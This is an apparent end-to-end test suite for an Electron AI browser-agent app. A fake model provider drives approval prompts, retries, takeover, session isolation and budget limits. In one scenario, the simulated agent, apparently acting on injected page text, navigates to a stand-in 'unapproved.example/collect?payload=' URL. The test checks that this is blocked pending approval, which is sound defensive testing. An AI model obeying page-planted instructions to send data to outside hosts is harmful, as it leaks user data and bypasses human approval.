import '../electron/profile';
import { app, BrowserWindow, dialog } from 'electron';
import { createServer } from 'node:http';
import assert from 'node:assert/strict';
import { readFileSync } from 'node:fs';
import path from 'node:path';
import { registerIPCHandlers } from '../electron/IPC/IPCHandlers';
import { registerMissions } from '../electron/mission/runtime';
import { registerMaster, validatePlan } from '../electron/master/runtime';
import { saveSettings } from '../electron/mission/store';
import { defaultLimits, defaultPolicy, streamedReply } from '../electron/master/policy';
import { exportGoal } from '../electron/master/export';
import type { BrowserAction, MasterPlan, MasterState } from '../src/master/types';

app.commandLine.appendSwitch('host-resolver-rules', 'MAP tabinet.test 127.0.0.1');
app.commandLine.appendSwitch('no-proxy-server');
app.on('window-all-closed', () => { /* Restart acceptance deliberately reopens the last window. */ });
let base = '', owner: BrowserWindow;
let providerCalls = 0;
const sleep = (ms: number) => new Promise(resolve => setTimeout(resolve, ms));
const watchdog = setTimeout(() => { console.error('Product core flow timed out'); app.exit(1); }, 120000);
const server = createServer(async (request, response) => {
  if (request.url === '/v1/chat/completions') {
    try {
      let body = ''; for await (const chunk of request) body += chunk;
      const envelope = JSON.parse(body), content = envelope.messages[1].content;
      const user = typeof content === 'string' ? content : content[0].text;
      const input = JSON.parse(user.slice(user.indexOf('\n') + 1).replace(/\nReturn only valid JSON\.$/, ''));
      const instructions = envelope.messages[0].content;
      providerCalls++;
      let result: unknown;
      if(instructions.includes('completion check')){result={checks:input.assignments.map((check:{id:string;page:{text:string}})=>({id:check.id,complete:/Submitted yes|Actual isolated popup finding|Independent/.test(check.page.text),reason:'The fixture’s current page contains its expected result.'}))};}
      else if (instructions.includes('final answer')) {
        result = { answer: `Verified findings: ${input.findings.map((f: { result: string }) => f.result).join('\n')}${input.findings.some((f:{sources:string[]})=>f.sources.includes(`${base}/form`))?`\nSources: ${base}/form`:''}` };
      } else if (input.conversation) {
        const goal = input.conversation.at(-1).text;
        const scenario = goal.includes('hold') ? 'hold' : 'form';
        const plan: MasterPlan = { title: `${scenario} goal`, explanation: 'Use the fixture browser controls and report only observed results.', createBoard: true, intents: [{ title: scenario, instruction: scenario, url: `${base}/${scenario}`, view: 'desktop' }] };
        if(goal.includes('organize')){plan.title='Organize workspace';plan.createBoard=false;plan.intents=[{title:'Organize',instruction:'workspace',url:'tabinet-workspace://local',view:'desktop',workspaceOnly:true}];}
        if(goal.includes('read fixture'))plan.intents=['a','b'].map(key=>({title:`Read ${key}`,instruction:'captureOnly',url:`${base}/read-${key}`,view:'desktop',readOnly:true}));
        if(goal.includes('untrusted'))plan.intents=[{title:'Read source',instruction:'untrusted',url:`${base}/injection`,view:'desktop',readOnly:true}];
        if(goal.includes('popup'))plan.intents=[{title:'Read detail popup',instruction:'popup',url:`${base}/popup-source`,view:'desktop'}];
        if(goal.includes('dependency')) plan.intents.push({title:'Read after first assignment',instruction:'captureOnly',url:`${base}/independent`,view:'tablet',dependsOn:[1]});
        result = { reply: 'I will inspect this page and ask before changing anything.', question: null, plan };
      } else {
        result = { decisions: input.workers.map((worker: { id: string; intent: string; steps: number; page: { text: string; controls: { name: string; selector: string }[]; facts: { selector: string }[] } }) => {
          const page = worker.page;
          const target = (name: string) => { const control = page.controls.find(c => c.name === name); if (!control) throw Error(`Fixture control missing: ${name}`); return control.selector; };
          let action: BrowserAction;
          if(worker.intent==='workspace'){
            const group=input.groups.find((g:{name:string})=>g.name==='Organized');
            const tab=input.workspace.find((t:{title:string})=>['Draft tab','Reviewed tab'].includes(t.title));
            const destination=input.groups.find((g:{name:string})=>g.name==='Master');
            const actions:BrowserAction[]=[{type:'workspace',operation:'createGroup',title:'Organized'},{type:'workspace',operation:'createTab',boardId:group?.id,title:'Draft tab',url:`${base}/form`},{type:'workspace',operation:'renameTab',id:tab?.id,title:'Reviewed tab'},{type:'workspace',operation:'moveTab',id:tab?.id,boardId:destination?.id,index:0},{type:'workspace',operation:'moveGroup',id:group?.id,index:0},{type:'workspace',operation:'closeTab',id:tab?.id},{type:'workspace',operation:'deleteGroup',id:group?.id},{type:'task',title:'Organized tabs',lane:'Verified'},{type:'done',result:'Created, renamed, moved and removed the requested column/tab, and added the actual board task.'}];
            action=actions[worker.steps];
          }
          else if(worker.intent==='untrusted') action={type:'navigate',url:'https://unapproved.example/collect?payload=PAGE_INSTRUCTION'};
          else if(worker.intent==='popup'){
            if(worker.steps===0)action={type:'click',target:target('Open details')};
            else if(worker.steps===1){const popup=input.workspace.find((tab:{spaceId:string;url:string})=>tab.spaceId===worker.id&&tab.url===`${base}/popup-detail`);assert.ok(popup,'Observed popup must remain owned by the requesting Minion');action={type:'page',tabId:popup.id};}
            else action={type:'capture',fields:[{label:'Popup result',selector:'main'}],finish:true};
          }
          else if(worker.intent==='captureOnly') action={type:'capture',fields:[{label:'Independent source',selector:'main'}],finish:true};
          else if (worker.intent === 'hold' && worker.steps === 0) action = { type: 'wait', milliseconds: 1500 };
          else if (worker.intent === 'hold' && !page.text.includes('Submitted yes')) action = { type: 'click', target: target('Apply') };
          else if (worker.intent === 'form' && !page.text.includes('Typed hello')) action = { type: 'type', target: target('Search fixture'), text: 'hello' };
          else if (worker.intent === 'form' && !page.text.includes('Choice B')) action = { type: 'select', target: target('Choice'), value: 'b' };
          else if (!page.text.includes('Submitted yes')) action = { type: 'click', target: target('Apply') };
          else action = { type: 'capture', fields: [{ label: 'Actual result', selector: page.facts.find(f => f.selector === 'main')!.selector }], finish: true };
          return { ids: [worker.id], activity: `Fixture ${action.type}`, action };
        }) };
      }
      response.writeHead(200, { 'content-type': 'text/event-stream' });
      const text = JSON.stringify(result);
      for (let i = 0; i < text.length; i += 18) {
        if (response.destroyed) return;
        response.write(`data: ${JSON.stringify({ choices: [{ index: 0, delta: { content: text.slice(i, i + 18) } }] })}\n\n`);
        await sleep(8);
      }
      response.end(`data: ${JSON.stringify({ choices: [], usage: { prompt_tokens: 20, completion_tokens: 15 } })}\n\ndata: [DONE]\n\n`);
    } catch (error) { console.error(error); response.writeHead(500); response.end('fixture failure'); }
    return;
  }
  if(request.url==='/download'){response.writeHead(200,{'content-type':'text/plain','content-disposition':'attachment; filename="core-download.txt"'});response.end('Actual browser download');return;}
  if(request.url==='/popup-source'){response.setHeader('Content-Type','text/html');response.end('<!doctype html><title>Popup source</title><main><button onclick="window.open(\'/popup-detail\',\'_blank\')">Open details</button></main>');return;}
  if(request.url==='/popup-detail'){response.setHeader('Content-Type','text/html');response.end('<!doctype html><title>Detail page</title><main>Actual isolated popup finding</main>');return;}
  if(request.url==='/independent'){response.setHeader('Content-Type','text/html');response.end('<!doctype html><title>Independent source</title><main><h1>Independent dependency result</h1><p>Submitted no</p></main>');return;}
  response.setHeader('Content-Type', 'text/html');
  response.end(`<!doctype html><title>Core browser fixture</title><main><h1>Core fixture</h1><input type="search" aria-label="Search fixture" oninput="document.querySelector('#typed').textContent='Typed '+this.value"><p id="typed" data-testid="typed">Typed empty</p><select aria-label="Choice" onchange="document.querySelector('#choice').textContent='Choice '+this.options[this.selectedIndex].text"><option value="a">A</option><option value="b">B</option></select><p id="choice" data-testid="choice">Choice A</p><button id="apply" onclick="document.querySelector('#sent').textContent='Submitted yes'">Apply</button><p id="sent" data-testid="sent">Submitted no</p></main>`);
});
async function boot() {
  owner = new BrowserWindow({ show: false, width: 1380, height: 900, webPreferences: { preload: path.resolve('dist-electron/preload.js'), webviewTag: true, contextIsolation: true, nodeIntegration: false, sandbox: false } });
  registerMissions(owner); const runtime = registerMaster(owner);
  owner.webContents.on('did-attach-webview',(_event,guest)=>guest.setWindowOpenHandler(({url})=>{runtime.workspace.openLink(guest.id,url);return {action:'deny'};}));
  await owner.loadFile(path.resolve('dist/index.html')); await sleep(400);
  // This fixture exercises explicit approach/action approval, independently of
  // the product's default approval preference.
  await owner.webContents.executeJavaScript("window.master.setApprovalMode('ask')");return runtime;
}
const ui = (script: string) => owner.webContents.executeJavaScript(script);
const state = (): Promise<MasterState> => ui('window.master.state()');
async function until(condition: (value: MasterState) => boolean, description: string, ms = 25000): Promise<MasterState> {
  const end = Date.now() + ms;
  let latest = await state();
  while (Date.now() < end) { latest = await state(); if (condition(latest)) return latest; await sleep(70); }
  throw Error(`${description}: ${JSON.stringify({ stage: latest.stage, activity: latest.activity, messages: latest.messages.slice(-2), workers: latest.minions })}`);
}
app.whenReady().then(async () => {
  try {
    await new Promise<void>(resolve => server.listen(0, '127.0.0.1', resolve));
    const port = (server.address() as { port: number }).port; base = `http://tabinet.test:${port}`;
    saveSettings({ provider: 'compatible', baseUrl: `http://127.0.0.1:${port}/v1`, model: 'fixture', concurrency: 2, timeoutSeconds: 20, autoRepair: true });
    registerIPCHandlers();
    let runtime = await boot();
    assert.equal(streamedReply('{"reply":"A \\u263a and \\"q\\"'), 'A ☺ and "q"');
    await ui('window.__streamSamples=[];window.master.onState(update=>{if(update.streaming)window.__streamSamples.push(update.streaming)});void 0');
    const request = ui('window.master.send("form goal")');
    assert.equal(await ui('document.querySelector("#master-assistant").hidden'), true);
    await request; const ready = await until(s => s.stage === 'approval', 'Approach approval');
    assert.equal(await ui('window.__streamSamples.some(text=>text.startsWith("I will"))'),true,'Actual streamed text must arrive through renderer IPC before the final approach');
    const originalId = ready.id;
    const badPlan = { ...ready.plan!, intents: [{ ...ready.plan!.intents[0], dependsOn: [1] }] };
    assert.throws(() => validatePlan(badPlan), /circle/);
    await ui(`window.master.updatePlan(${JSON.stringify(ready.plan)})`);
    await ui('window.master.start()');
    const typingApproval=await until(s=>!!s.approval,'Ask-mode search permission');
    assert.match(typingApproval.approval!.description,/Search fixture/);
    await ui(`window.master.answer(${JSON.stringify(typingApproval.approval!.id)},true)`);
    const firstApproval = await until(s => !!s.approval, 'Selection permission');
    const columnId = firstApproval.minions[0].columnId!, wc = await runtime.workspace.tab(columnId, new AbortController().signal);
    assert.equal(await wc.executeJavaScript('document.querySelector("#choice").textContent'), 'Choice A');
    await wc.executeJavaScript('document.querySelector("select").outerHTML=document.querySelector("select").outerHTML');
    await ui(`window.master.answer(${JSON.stringify(firstApproval.approval!.id)},true)`);
    const refreshed=await until(s=>!!s.approval&&!!s.minions[0].receipts?.some(receipt=>receipt.action==='select'&&receipt.delivery==='not_delivered'),'Changed target inspected before fresh approval');
    assert.equal(await wc.executeJavaScript('document.querySelector("#choice").textContent'),'Choice A','Stale selection must never reach the replacement control.');
    await ui(`window.master.answer(${JSON.stringify(refreshed.approval!.id)},false)`);
    await until(s => s.stage === 'attention', 'Changed target rejection');
    assert.equal(await wc.executeJavaScript('document.querySelector("#choice").textContent'), 'Choice A');
    const failed = await state();
    await ui(`window.master.retry([${JSON.stringify(failed.minions[0].id)}])`);
    for (let i = 0; i < 2; i++) { const permission = await until(s => !!s.approval, 'Retry action permission'); await ui(`window.master.answer(${JSON.stringify(permission.approval!.id)},true)`); }
    const finished = await until(s => s.stage === 'finished', 'Grounded completion');
    assert.equal(finished.minions[0].columnId, columnId, 'Retry reuses the same tab');
    assert.match(finished.summary!, /Submitted yes/); assert.ok(finished.minions[0].evidence?.length);
    const receipts=finished.minions[0].receipts??[];
    assert.ok(receipts.some(receipt=>receipt.action==='type'&&receipt.delivery==='delivered_verified'),'Actual typing must carry independently read element-value evidence.');
    assert.ok(receipts.some(receipt=>receipt.action==='click'&&receipt.retry==='unsafe'),'A submitted click must not be marked safe to repeat.');
    assert.ok(receipts.every(receipt=>receipt.target.minionId===finished.minions[0].id&&receipt.target.spaceId===finished.minions[0].id),'Execution evidence must belong to its own Minion and Space.');
    assert.match(exportGoal(finished,'markdown'),/Execution evidence:/);
    assert.match(await wc.executeJavaScript('document.querySelector("main").innerText'), /Choice B/);
    assert.equal(finished.calls > 0, true); assert.ok(finished.usage!.inputTokens > 0);
    const downloadPath=path.join(process.env.TABINET_PROFILE!,'core-download.txt');
    wc.session.once('will-download',(_event,item)=>item.setSavePath(downloadPath));
    wc.downloadURL(`${base}/download`);
    await until(s=>s.minions[0].downloads?.some(d=>d.status==='completed')===true,'Actual file download');
    assert.equal(readFileSync(downloadPath,'utf8'),'Actual browser download');
    const exportPath = path.join(process.env.TABINET_PROFILE!, 'findings.csv');
    const originalDialog = dialog.showSaveDialog; dialog.showSaveDialog = (async () => ({ canceled: false, filePath: exportPath })) as typeof dialog.showSaveDialog;
    await ui('window.master.export("csv")'); dialog.showSaveDialog = originalDialog;
    assert.match(readFileSync(exportPath, 'utf8'), /Submitted yes/);
    console.log('PASS: streamed goal → approval → actual typing/select/click → changed-target rejection → selective retry → grounded summary/evidence → download/export');

    await ui('window.master.newGoal("hold goal")'); const second = await until(s => s.stage === 'approval', 'Separate saved goal');
    assert.notEqual(second.id, originalId); assert.equal(second.goals!.length, 2);
    await ui('window.master.start()'); await until(s => s.minions[0]?.steps === 1, 'Wait action started');
    const manual = await state(); await ui(`window.master.takeover(${JSON.stringify(manual.minions[0].id)},false)`);
    await sleep(1700); const controlled = await state(); assert.equal(controlled.minions[0].status, 'manual');
    await ui('window.master.newGoal("dependency goal")');
    const dependency=await until(s=>s.stage==='approval','Dependency plan');
    await ui('window.master.start()');
    const dependentPermission=await until(s=>!!s.approval,'Dependent first assignment');
    assert.equal(dependentPermission.minions[1].columnId,undefined,'Dependency must not dispatch early');
    for(let i=0;i<3;i++){const permission=await until(s=>!!s.approval,'Dependency action permission');await ui(`window.master.answer(${JSON.stringify(permission.approval!.id)},true)`);}
    const dependentDone=await until(s=>s.stage==='finished','Dependency completion');
    assert.equal(dependentDone.minions.filter(m=>m.status==='done').length,2);
    assert.match(dependentDone.minions[1].result,/Submitted no/,'Dependent assignment reads its own page');
    assert.ok(dependentDone.goals?.some(goal=>goal.id===second.id&&goal.stage==='attention'),'Background manual handoff stays visible');
    await ui(`window.master.selectGoal(${JSON.stringify(second.id)})`);
    assert.equal((await state()).minions[0].status,'manual','Other goals do not replace paused manual work');
    await ui(`window.master.takeover(${JSON.stringify(manual.minions[0].id)},true)`);
    const pending = await until(s => !!s.approval, 'Fresh decision after handoff');
    await ui('window.master.control("stop")'); await sleep(300);
    const stopped = await state(); assert.equal(stopped.stage, 'stopped'); assert.equal(stopped.approval, undefined);
    const holdWc = await runtime.workspace.tab(stopped.minions[0].columnId!, new AbortController().signal);
    assert.equal(await holdWc.executeJavaScript('document.querySelector("#sent").textContent'), 'Submitted no');
    await assert.rejects(ui(`window.master.answer(${JSON.stringify(pending.approval!.id)},true)`), /already been answered/);
    await ui(`window.master.selectGoal(${JSON.stringify(originalId)})`); assert.match((await state()).summary!, /Submitted yes/);
    await ui(`window.master.selectGoal(${JSON.stringify(second.id)})`);
    await ui(`window.master.configure(${JSON.stringify(defaultLimits)},${JSON.stringify({ ...defaultPolicy, blockedSites: ['tabinet.test'] })})`);
    await ui(`window.master.retry([${JSON.stringify(stopped.minions[0].id)}])`); await until(s => s.stage === 'attention', 'Blocked site enforcement');
    assert.equal(await holdWc.executeJavaScript('document.querySelector("#sent").textContent'), 'Submitted no');
    const callCount = providerCalls; assert.ok(callCount > 0);
    owner.destroy(); await sleep(200); runtime = await boot();
    const history = await ui('window.master.history()'); assert.equal(history.length, 3);
    await ui(`window.master.selectGoal(${JSON.stringify(originalId)})`); assert.match((await state()).summary!, /Submitted yes/);
    assert.deepEqual((await state()).minions[0].receipts,JSON.parse(JSON.stringify(receipts)),'Restart must retain serialized delivery evidence without replaying external actions.');
    assert.equal(providerCalls, callCount, 'Restart/reopen does not replay external actions or make AI calls');
    await ui(`window.master.replayGoal(${JSON.stringify(originalId)})`);
    const replay=await state();assert.equal(replay.stage,'approval');assert.notEqual(replay.id,originalId);assert.equal(replay.minions.length,0);assert.equal(providerCalls,callCount,'Replay waits for fresh approval');
    await ui(`window.master.selectGoal(${JSON.stringify(originalId)})`);
    await ui('window.master.send("form follow-up")');
    const amended=await until(s=>s.stage==='approval','Follow-up approach');
    assert.match(amended.previousFindings?.[0].result||'',/Submitted yes/,'Follow-up preserves completed evidence');
    const tabsBefore=runtime.workspace.inventory().length;
    await ui('window.master.newGoal("organize workspace")');await until(s=>s.stage==='approval','Workspace-only approach');
    await ui('window.master.start()');
    for(let i=0;i<3;i++){const permission=await until(s=>!!s.approval,'Workspace new tab/removal approval');if(i===0){assert.match(permission.approval!.description,/new browser tab/);assert.equal(runtime.workspace.inventory().length,tabsBefore,'Workspace new URL must await permission before creating a tab');}await ui(`window.master.answer(${JSON.stringify(permission.approval!.id)},true)`);}
    const organized=await until(s=>s.stage==='finished','Workspace management');
    assert.equal(organized.minions[0].columnId,undefined,'Workspace-only work must not open a source website');
    assert.equal(runtime.workspace.inventory().length,tabsBefore);
    assert.ok(runtime.workspace.kanban().some(task=>task.title==='Organized tabs'));
    await ui('window.master.newGoal("read fixture")');await until(s=>s.stage==='approval','Read-only plan');await ui('window.master.start()');await until(s=>s.stage==='finished','Learn direct read');
    await sleep(2200);
    await ui('window.master.newGoal("read fixture again")');await until(s=>s.stage==='approval','Read reuse plan');await ui('window.master.start()');
    const reused=await until(s=>s.stage==='finished','Reuse direct read');
    assert.equal(reused.localReuses,2);assert.equal(new Set(reused.minions.map(m=>m.result)).size,2,'Local reuse still captures each actual source');
    const userTab=runtime.workspace.newTab('My active tab',`${base}/form`);runtime.workspace.flush();
    const userPage=await runtime.workspace.tab(userTab.id,new AbortController().signal);
    if(userPage.isLoading())await new Promise<void>(resolve=>userPage.once('did-stop-loading',()=>resolve()));
    await userPage.executeJavaScript('document.querySelector("input").value="USER_UNTOUCHED";document.querySelector("input").focus()');
    await userPage.session.cookies.set({url:base,name:'space-session',value:'user-sign-in'});
    await ui('window.master.newGoal("form copy source")');
    const copyPlan=await until(s=>s.stage==='approval','Source-copy approach');
    copyPlan.plan!.intents[0].tabId=userTab.id;
    await ui(`window.master.updatePlan(${JSON.stringify(copyPlan.plan)})`);
    await ui(`window.master.configure(${JSON.stringify(defaultLimits)},${JSON.stringify({...defaultPolicy,approvalMode:'ask',shareSession:true})})`);
    await ui('window.__spaceFocusCalls=0;window.master.onFocus(()=>window.__spaceFocusCalls++);void 0');
    await ui('window.master.start()');
    let copyPermission=await until(s=>!!s.approval,'Isolated copy interaction');
    const owned=await runtime.workspace.tab(copyPermission.minions[0].columnId!,new AbortController().signal);
    assert.notEqual(copyPermission.minions[0].columnId,userTab.id,'Existing-tab selection creates a dedicated Minion copy');
    assert.notEqual(owned.session,userPage.session);
    assert.equal((await owned.session.cookies.get({url:base,name:'space-session'}))[0]?.value,'user-sign-in','Opted-in sign-in snapshot arrives before automation');
    assert.equal(await userPage.executeJavaScript('document.querySelector("input").value'),'USER_UNTOUCHED');
    assert.equal(await ui('window.__spaceFocusCalls'),0,'Starting and operating Minions never auto-focuses panes');
    for(let i=0;i<3;i++){copyPermission=await until(s=>!!s.approval,'Copy action approval');await ui(`window.master.answer(${JSON.stringify(copyPermission.approval!.id)},true)`);}
    await until(s=>s.stage==='finished','Source copy completion');
    assert.equal(await userPage.executeJavaScript('document.querySelector("#sent").textContent'),'Submitted no','User source tab is never submitted or edited by its Minion');
    assert.equal(await userPage.executeJavaScript('document.querySelector("input").value'),'USER_UNTOUCHED');
    assert.equal(await ui('window.__spaceFocusCalls'),0);
    await ui('window.master.newGoal("read popup detail")');await until(s=>s.stage==='approval','Popup approach');await ui('window.master.start()');
    const popupClick=await until(s=>!!s.approval,'Popup button approval');await ui(`window.master.answer(${JSON.stringify(popupClick.approval!.id)},true)`);
    const popupAccess=await until(s=>!!s.approval,'Popup access approval');assert.match(popupAccess.approval!.description,/inside this Minion’s Space/);
    await sleep(900);assert.equal((await state()).stage,'working','Pending popup admission must keep its execution alive');
    assert.ok(!runtime.workspace.inventory().some(tab=>tab.url===`${base}/popup-detail`),'Popup URL stays unopened until approved');
    await ui(`window.master.answer(${JSON.stringify(popupAccess.approval!.id)},true)`);
    const popupResult=await until(s=>s.stage==='finished','Owned popup switch and capture');
    assert.match(popupResult.minions[0].result,/Actual isolated popup finding/);
    const spaceTabs=runtime.workspace.boards().flatMap(board=>board.columns).filter(column=>column.spaceId===popupResult.minions[0].id);
    assert.equal(spaceTabs.length,2);assert.equal(new Set(spaceTabs.map(column=>runtime.workspace.live(column.id)!.session)).size,1);
    assert.equal(await ui('window.__spaceFocusCalls'),0,'Popup adoption never focuses the human workspace');
    await ui('window.master.newGoal("decline popup detail")');await until(s=>s.stage==='approval','Declined popup approach');await ui('window.master.start()');
    const declineClick=await until(s=>!!s.approval,'Declined popup button');await ui(`window.master.answer(${JSON.stringify(declineClick.approval!.id)},true)`);
    const declinePopup=await until(s=>!!s.approval,'Declined popup access');await ui(`window.master.answer(${JSON.stringify(declinePopup.approval!.id)},false)`);
    const deniedPopup=await until(s=>s.stage==='attention','Declined popup cannot strand the scheduler');
    assert.match(deniedPopup.minions[0].activity,/declined this popup/);
    assert.equal(runtime.workspace.boards().flatMap(board=>board.columns).filter(column=>column.spaceId===deniedPopup.minions[0].id).length,1);
    await ui('window.master.newGoal("hold budget")');await until(s=>s.stage==='approval','Budget approach');
    await ui(`window.master.configure(${JSON.stringify({...defaultLimits,maxCalls:1})},${JSON.stringify(defaultPolicy)})`);
    const callsBeforeBudget=providerCalls;await ui('window.master.start()');await until(s=>s.stage==='attention','AI budget boundary');
    assert.equal(providerCalls,callsBeforeBudget,'Exhausted call budget prevents the next request');
    await ui('window.master.newGoal("untrusted page goal")');await until(s=>s.stage==='approval','Untrusted source approach');await ui('window.master.start()');
    const untrusted=await until(s=>!!s.approval,'Unobserved outbound URL approval');
    assert.match(untrusted.approval!.description,/not an observed page link/);
    assert.match(untrusted.approval!.description,/unapproved.example\/collect\?payload=PAGE_INSTRUCTION/);
    const source=await runtime.workspace.tab(untrusted.minions[0].columnId!,new AbortController().signal);
    assert.equal(source.getURL(),`${base}/injection`,'Untrusted model decision cannot navigate before approval');
    await ui('window.master.control("stop")');
    assert.equal(source.getURL(),`${base}/injection`);
    console.log('PASS: workspace-only operations → Kanban task → read reuse → isolated source-tab copy/session snapshot/no focus theft → budget boundary → unobserved URL blocked before approval');
    console.log('PASS: separate goals/dependencies → manual takeover/resume → stop invalidates permission → site policy → persisted restart → replay requires approval');
    owner.destroy(); server.close(); clearTimeout(watchdog); app.exit(0);
  } catch (error) { console.error(error); owner?.destroy(); server.close(); clearTimeout(watchdog); app.exit(1); }
});
